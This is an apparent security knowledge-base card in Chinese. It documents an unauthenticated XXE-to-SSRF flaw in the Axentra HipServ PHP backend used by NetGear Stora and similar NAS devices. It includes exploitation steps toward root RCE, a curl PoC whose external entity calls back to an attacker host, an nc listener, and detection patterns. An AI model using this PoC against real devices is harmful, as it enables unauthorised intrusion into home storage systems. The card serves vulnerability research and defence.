---
id: web-generic-xxe-rest-aggregator-loadxml-libxml-old-external-entity-ssrf
title: 未授权 REST XML 聚合端点 + 旧版 libxml（<2.9）默认加载外部实体：DOMDocument::loadXML 未禁用 entity loader，外部参数实体 %dtd SYSTEM 触发回连/SSRF（Axentra HipServ NAS / NetGear Stora 等）
type: scenario
domain: web
path: web/generic/xxe
technique: rest-aggregator-loadxml-old-libxml-external-entity-ssrf
tags:
- php
- xxe
- ssrf
- libxml
- domdocument
- rest-api
- unauthenticated
- nas
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:51:33+08:00'
  notes: 已对照原文核对（AxAggregatorRESTService requiresAuth=false、loadResourceClass、loadXML 片段、libxml<2.9 说明、curl/nc PoC）；未实测
url: /docs/web/generic/xxe/web-generic-xxe-rest-aggregator-loadxml-libxml-old-external-entity-ssrf/
draft: false
kb_aliases:
- Axentra HipServ
- NetGear Stora
- SeaGate Home
- Medion LifeCloud
- RESTAPIController
- aggregator/xml
- XMLAggregator
- loadXML 外部实体
- libxml 2.9 之前 XXE
- 外部参数实体 回连 SSRF
- 未授权 XXE
---

## 一句话结论

Axentra HipServ（NetGear Stora / SeaGate Home / Medion LifeCloud 等 NAS 的 PHP 后端）的 REST 入口 `/api/2.0/rest/aggregator/xml` 由 `AxAggregatorRESTService` 处理（`$requiresAuthenticatedHipServUser = false`，URI 为 `xml` 时加载 `AxXMLAggregatorRESTResource`）；该资源直接 `new DOMDocument(); $mDoc->loadXML($requestBody, LIBXML_NOBLANKS);`，固件所用 libxml2 低于 2.9 默认加载外部实体且代码未 `libxml_disable_entity_loader(true)` → 未授权 XXE：DOCTYPE 内 `<!ENTITY % dtd SYSTEM "http://attacker/XXE_CHECK"> %dtd;` 即可让设备向攻击者发起 HTTP 请求（XXE→SSRF 原语；聚合器的 `<request href method>` 也能代发内部请求）。

## 原理

- **路由与服务自动加载**：REST 请求经 `RESTAPIController.php` 路由，按 `/var/www/html/classes/REST/services/<service>/` 加载服务类；`AxAggregatorRESTService.php` 里 `private $requiresAuthenticatedHipServUser = false;`（无需登录）、`private $serviceName = 'aggregator';`，当 `count($URIArray)==1 && $URIArray[0]=='xml'` 时调 `loadResourceClass('XMLAggregator')`；`AxAbstractRESTService.php` 的 `loadResourceClass` 拼出 `'Ax' . 前缀 . ucfirst($resourceName) . 'RESTResource'` 并 `require_once( REST_SERVICES_DIR . $this->serviceName . '/' . $className . '.php' )` → 加载 `AxXMLAggregatorRESTResource.php`。
- **XXE 根因**：`AxXMLAggregatorRESTResource.php` 第 16 行：
  `$mDoc = new DOMDocument(); if ( ( ($requestBody == '' || !$mDoc->loadXML( $requestBody, LIBXML_NOBLANKS )) || !$mRequestsNode = $mDoc->documentElement || $mRequestsNode->nodeName != 'requests' ) ) { ... }`
  未调用 `libxml_disable_entity_loader(true)`，也未传禁用外部实体的选项。libxml2 从 2.9 起默认不加载外部实体，但 HipServ 2.6 固件带的 libxml2 更老、默认启用外部实体加载 → DOCTYPE 外部参数实体被解析并按其 SYSTEM URL 发起请求。
- **盲 XXE 验证（外带 HTTP）**：POST 带 DOCTYPE 的 XML 到 `http://axentra.local/api/2.0/rest/aggregator/xml`，外部参数实体 `%dtd SYSTEM "http://<攻击机>:9091/XXE_CHECK"` 会被取，攻击机 `nc -lvk 9091` 看到来自设备的 `GET /XXE_CHECK HTTP/1.0` + `Host: ...:9091`。
- **SSRF 语义**：聚合器本身按 `<request href="/api/2.0/rest/3rdparty/facebook/" method="GET">` 代为请求本机 API 并回 `responses`；配合 XXE，设备可向任意可达地址（内网/本机端口）发起 HTTP 请求。
- **边界**：直接 XXE 读 SQLite 数据库等二进制文件效果差（原文试过 php://filter 也不理想），所以原文用它做 SSRF 跳板去打本机管理服务，最终 RCE（见关联卡）。
- **环境线索**：所有 PHP 文件用旧版 IONCube 编码（解码后源码可读）；`/etc/php.ini` 虽有 `register_globals = on`，但代码变量初始化规范，未找到可利用点。

## 触发条件

- 存在未授权（或攻击者可达）的 XML 解析接口：HTTP body 可控，交给 `DOMDocument::loadXML`/SimpleXML 等 libxml 解析。
- 目标 libxml2 < 2.9（外部实体默认启用），或代码在 ≥2.9 上显式启用（LIBXML_NOENT / `libxml_disable_entity_loader(false)`）；未禁止 DOCTYPE/外部实体。
- 设备能访问攻击者服务器（回连）或能访问指定内网/本机地址（SSRF）。
- 输入校验不拦 `<!DOCTYPE`、`<!ENTITY`（很多接口会重写/拒绝，此接口直接把 body 交给 loadXML）。

## 利用步骤

1. 解码固件/读源码（binwalk 提取后 webroot `/var/www/html/html`，后端 `/var/www/html`；旧版 IONCube 可解），定位 `RESTAPIController.php`→`classes/REST/services/` 各服务的 `$requiresAuthenticatedHipServUser` 与 URI 分支。
2. 选中 `aggregator/xml` 后，先验证回连：发 XML 带 `<!DOCTYPE requests [ ... <!ENTITY % dtd SYSTEM "http://<攻击机>:9091/XXE_CHECK"> %dtd; ]>`，攻击机监听收到请求即确认 XXE。
3. 探索外部 DTD 读文件/端口扫描（文本文件可读；二进制库读不出，可改走 SSRF）。
4. 用 XXE 让设备向内网地址发起 HTTP 请求：原始 SYSTEM 指到攻击者的 302 跳转页或本地目标，把载荷送进本机仅监听服务（127.0.0.1:2000 的 XML 命令代理，见关联卡）。
5. 进一步获得 root 执行。

## PoC

```bash
# 触发 XXE 回连（原文）
curl -kd '<?xml version="1.0"?><!DOCTYPE requests [ <!ELEMENT request (#PCDATA)> <!ENTITY % dtd SYSTEM "http://<attacker>:9091/XXE_CHECK"> %dtd; ]> <requests> <request href="/api/2.0/rest/3rdparty/facebook/" method="GET"></request> </requests>' http://axentra.local/api/2.0/rest/aggregator/xml
# 攻击机: nc -lvk 9091
# Connection from [axentra.local] ...
# GET /XXE_CHECK HTTP/1.0
# Host: <attacker>:9091
```

```php
// AxAbstractRESTService.php（片断）
function loadResourceClass($resourceName) {
    $resourceClassName = 'Ax' . $this->resourcesClassNamePrefix . ucfirst($resourceName) . 'RESTResource';
    require_once( REST_SERVICES_DIR . $this->serviceName . '/' . $resourceClassName . '.php' );
    return $resourceClassName;
}
// AxXMLAggregatorRESTResource.php（片断）
$mDoc = new DOMDocument();
if ( ( ($requestBody == '' || !$mDoc->loadXML( $requestBody, LIBXML_NOBLANKS )) || !$mRequestsNode = $mDoc->documentElement || $mRequestsNode->nodeName != 'requests' )) { ... throw ...; }
```

## 变体与关联

- 关联：[[web-generic-xxe-php-libxml-noent-inband-file-read]]（≥2.9 需显式 LIBXML_NOENT 的普通情况）、[[web-php-deserialization-xxe-entity-phar-thinkphp50-webshell]]（同 libxml<2.9 前置改打 phar://）、[[web-generic-xxe-metinfo-600-pay-donotify-rawpost-oob]]、[[web-generic-xxe-external-entity-internal-port-scan]]（XXE 端口探测）、[[web-generic-xxe-system-uri-invalid-302-location-payload-redirect]]（本链把载荷送进本机服务的 302 技巧）、[[web-generic-ssrf-local-xml-command-proxy-daemon-param-backtick-root-rce]]（本链最终 root RCE）。
- 变体：外部参数实体（`%dtd;`）用于盲 XXE/OOB 回连；也可用通用实体 `SYSTEM "file:///..."` 直接读文本文件（open_basedir 不拦 libxml 的 file 读）；老 libxml 还会跟随 HTTP 重定向。
- 边界：libxml ≥2.9 且未显式启用外部实体时不成立；二进制数据库读取困难；写文件（expect:// 等）视扩展而定。

## 检测与防御

- 审计：grep `loadXML(`、`simplexml_load_string(`、`XMLReader`；确认是否在解析前调用 `libxml_disable_entity_loader(true)`（PHP<8）以及固件 libxml2 版本；REST 服务是否因 `requiresAuth=false` 暴露。
- 防御：升级 libxml2 ≥ 2.9 与 PHP 8；解析前禁用外部实体/拒绝 DOCTYPE；XML 输入 schema 白名单；未授权服务最小化；限制设备出站（尤其是到 127.0.0.1 管理与内网段）。
- 检测：请求体含 `<!DOCTYPE`、`<!ENTITY`、`%dtd`、`SYSTEM "http`；设备向陌生域名发 HTTP 的 DNS/出站日志；异常内部端口访问。
